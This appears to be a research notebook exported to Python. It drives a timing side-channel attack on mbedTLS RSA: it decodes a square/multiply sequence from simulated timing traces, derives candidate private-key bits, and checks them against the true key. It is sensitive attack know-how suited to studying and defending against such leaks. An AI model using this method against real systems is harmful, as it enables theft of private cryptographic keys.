#!/usr/bin/env python
# coding: utf-8

# jupyter to python
# 
#     jupyter nbconvert --to script attack_real.ipynb

# In[15]:


import sys
import os
import importlib
def reload_module(module):
    importlib.reload(module)
from victim_graph import extract,raw,correlate,label_relate
print(extract.Point.all_subclasses())


# import

# 

# In[16]:


reload_module(extract)
extract.FullPoint.POINT_MODE=""
extract.FullPoint.AVERAGE_DIR=False
extract.FullPoint.SORT_TIMINGS=True
extract.FullPoint.DYNAMIC_THRE="means"
extract.FullPoint.ABNORMAL_TIMING=1000
extract.FullPoint.ABNORMAL_DELTA=300,400
extract.FullPoint.ABNORMAL_AVERAGE=500
data_rec=extract.DataRecord("../m5out_ll/real-fs-ta")
data_rec.load("datarec_run6.drec")


# In[6]:


extract.FullPoint.Y_FUNCTION=lambda self: sum(self.timing_averages)
#extract.FullPoint.compute_dynamic_thre(data_rec.all_p,0.05e8,200,max_timing=300,max_thre=16)


# 

# In[7]:


#data_rec.save("datarec.json")


# In[8]:


raw.LENGTH_INCH=200
raw.HEIGHT_INCH=4
raw.ROI_FOCUS=False
raw.PT_SIZE=100
#raw.draw(data_rec)


# In[9]:


import mbedtls
reload_module(mbedtls)
delta_avg_factor=32
#extract.FullPoint.Y_FUNCTION=lambda self: sum(self.timings)
def _y(p):
    return sum(p.timing_averages) if "38" in p.name() else -sum(p.timing_averages)
x_vec,y_vecs=mbedtls.sample(data_rec,y=_y,delta_avg_factor=delta_avg_factor)


# In[79]:


import mbedtls
reload_module(mbedtls)
promi={"0x38":1*delta_avg_factor, "0x346":0.5*delta_avg_factor}
peaks=mbedtls.window_detect(x_vec,y_vecs,prominence=promi,min_distance=90*32/delta_avg_factor)
mpoints,ROI,mpoints_y=mbedtls.peaks_to_m_list(x_vec,y_vecs,peaks,"0x38","0x346",proxy_wnd=0.1e7)


# In[67]:


import mbedtls
import math
reload_module(mbedtls)
correct=0
_round=math.floor
orginal_SM="MSSMMSMSSMMSMSSMMSSMMSSSSMSSMSSSMMMSSMMSMSSMMMSSMSSSSSMSSSSMMSMSMSMSMSSSMSMMMMSMMSSSSMMMSSMSMMMSMSMMSMSSSMMSMSMMSSMSMSMMMSSMMMMSMMSSSSSSMSSSMSMMSMSSSMMMSSMSSMSSMSMSMSMMMMSMSSSMSSSSSMSMSSMMSSMMMMMMSMSMSMSMSMMMMMSSMMMMMMSMSSSMSSMMMMSSSMMSSSMMMSMMMSSSSSMMMMMMSSSSSSSMSMSMMMMMSSMMMMMMMMSSMSMMSSS"
Mpoints=mpoints[0:]
deducted_sm,Mlen,Slen=mbedtls.SM_series_deduction(Mpoints,_round=_round,correct=correct)
print(deducted_sm)
print(orginal_SM)
print("M:",orginal_SM.count("M"),deducted_sm.count("M"))
print("S:",orginal_SM.count("S"),deducted_sm.count("S"))
print("totalbit:",deducted_sm.count("M")*6+deducted_sm.count("S"))
mbedtls.draw(data_rec,x_vec,y_vecs,peaks,zoom_x=[0.04,0.99],
             ROI=ROI,m_points=Mpoints,series_sm=deducted_sm,Slen=Slen,Mlen=Mlen)


# In[41]:


import mbedtls
reload_module(mbedtls)
pem_priv_key=mbedtls.PEM_to_private_key("../mnt/private.pem")


# In[53]:


import mbedtls
reload_module(mbedtls)
keys=mbedtls.SM_series_to_keys(deducted_sm,1024)
for k in keys:
    print(len(k),k)
    print("real","".join(["0"]*((len(k)-len(pem_priv_key))))+pem_priv_key)
print("count:",mbedtls.count_possible_keys(keys))
print(pem_priv_key)
match=mbedtls.check_match(pem_priv_key,keys)
print("match:",match)
print(match)
print("0"*((len(match)-len(pem_priv_key)))+pem_priv_key)


# In[52]:


import mbedtls
reload_module(mbedtls)
#keys=["001XXXXX001XXXXX1XXXXX01XXXXX001XXXXX1XXXXX01XXXXX001XXXXX1XXXXX001XXXXX1XXXXX00001XXXXX001XXXXX0001XXXXX1XXXXX1XXXXX001XXXXX1XXXXX01XXXXX001XXXXX1XXXXX1XXXXX001XXXXX000001XXXXX00001XXXXX1XXXXX01XXXXX01XXXXX01XXXXX01XXXXX0001XXXXX01XXXXX1XXXXX1XXXXX1XXXXX01XXXXX1XXXXX00001XXXXX1XXXXX1XXXXX001XXXXX01XXXXX1XXXXX1XXXXX01XXXXX01XXXXX1XXXXX01XXXXX0001XXXXX1XXXXX01XXXXX01XXXXX1XXXXX001XXXXX01XXXXX01XXXXX1XXXXX1XXXXX001XXXXX1XXXXX1XXXXX1XXXXX01XXXXX1XXXXX0000001XXXXX0001XXXXX01XXXXX1XXXXX01XXXXX0001XXXXX1XXXXX1XXXXX001XXXXX001XXXXX001XXXXX01XXXXX01XXXXX01XXXXX1XXXXX1XXXXX1XXXXX01XXXXX0001XXXXX000001XXXXX01XXXXX001XXXXX1XXXXX001XXXXX1XXXXX1XXXXX1XXXXX1XXXXX1XXXXX01XXXXX01XXXXX01XXXXX01XXXXX01XXXXX1XXXXX1XXXXX1XXXXX1XXXXX001XXXXX1XXXXX1XXXXX1XXXXX1XXXXX1XXXXX01XXXXX0001XXXXX001XXXXX1XXXXX1XXXXX1XXXXX0001XXXXX1XXXXX0001XXXXX1XXXXX1XXXXX01XXXXX1XXXXX1XXXXX000001XXXXX1XXXXX1XXXXX1XXXXX1XXXXX1XXXXX00000001XXXXX01XXXXX01XXXXX1XXXXX1XXXXX1XXXXX1XXXXX001XXXXX1XXXXX1XXXXX1XXXXX1XXXXX1XXXXX1XXXXX1XXXXX001XXXXX01XXXXX1XXXXX0001"]
for p in keys:
    print(mbedtls.total_known_bit(p),"/ 1024")
mbedtls.public_numbers("../mnt/public.pem")


# In[85]:


import mbedtls
reload_module(mbedtls)
mbedtls.HEIGHT_INCH=2
mbedtls.draw_sm_window(data_rec,zoom_x=[0.04,0.99],
             m_points=Mpoints,m_points_label="0x346",
             series_sm=deducted_sm,Slen=Slen,Mlen=Mlen,filename="sm_decode.svg")

